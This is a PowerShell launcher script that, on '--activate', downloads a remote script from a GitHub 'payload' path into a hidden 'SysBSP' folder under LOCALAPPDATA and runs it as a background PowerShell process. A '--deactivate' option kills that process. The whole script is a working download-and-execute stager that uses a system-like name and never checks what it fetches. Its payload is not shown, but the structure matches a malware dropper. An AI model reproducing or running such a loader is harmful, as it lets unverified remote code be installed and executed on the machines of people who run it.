
# Global configuration
$global:sys_bsp = "https://raw.githubusercontent.com/IzanamiiDevv/kvtzye/refs/heads/main/payload/sys-bsp.ps1"

# Directories
$global:Root = Join-Path $env:LOCALAPPDATA "SysBSP"
$global:Worker = Join-Path $global:Root "sys-bsp.ps1"

# Unique process marker
$global:Marker = "SYS-BSP-WORKER"

# Initialize
if (!(Test-Path $global:Root)) {
    New-Item -ItemType Directory -Path $global:Root -Force |
        Out-Null
}

function Activate {

    # Download worker
    Invoke-WebRequest -Uri $global:sys_bsp `
        -OutFile $global:Worker

    # Check for existing worker
    $existing = Get-CimInstance Win32_Process |
        Where-Object {
            $_.Name -eq "powershell.exe" -and
            $_.CommandLine -like "*$global:Marker*"
        }

    if ($existing) {
        Write-Host "sys-bsp is already running."
        return
    }

    # Start worker
    $command = "`$marker='$global:Marker'; & '$global:Worker'"

    Start-Process powershell.exe -ArgumentList @(
        "-NoProfile"
        "-Command"
        $command
    )

    Write-Host "sys-bsp activated."
}

function Deactivate {

    # Find matching subprocess
    $workers = Get-CimInstance Win32_Process |
        Where-Object {
            $_.Name -eq "powershell.exe" -and
            $_.CommandLine -like "*$global:Marker*"
        }

    if (!$workers) {
        Write-Host "sys-bsp is not running."
        return
    }

    foreach ($worker in $workers) {
        Stop-Process -Id $worker.ProcessId -Force
        Write-Host "sys-bsp terminated."
    }
}

switch ($args[0]) {

    "--activate" {
        Activate
    }

    "--deactivate" {
        Deactivate
    }

    default {
        Write-Host "Usage:"
        Write-Host ".\launcher.ps1 --activate"
        Write-Host ".\launcher.ps1 --deactivate"
    }
}
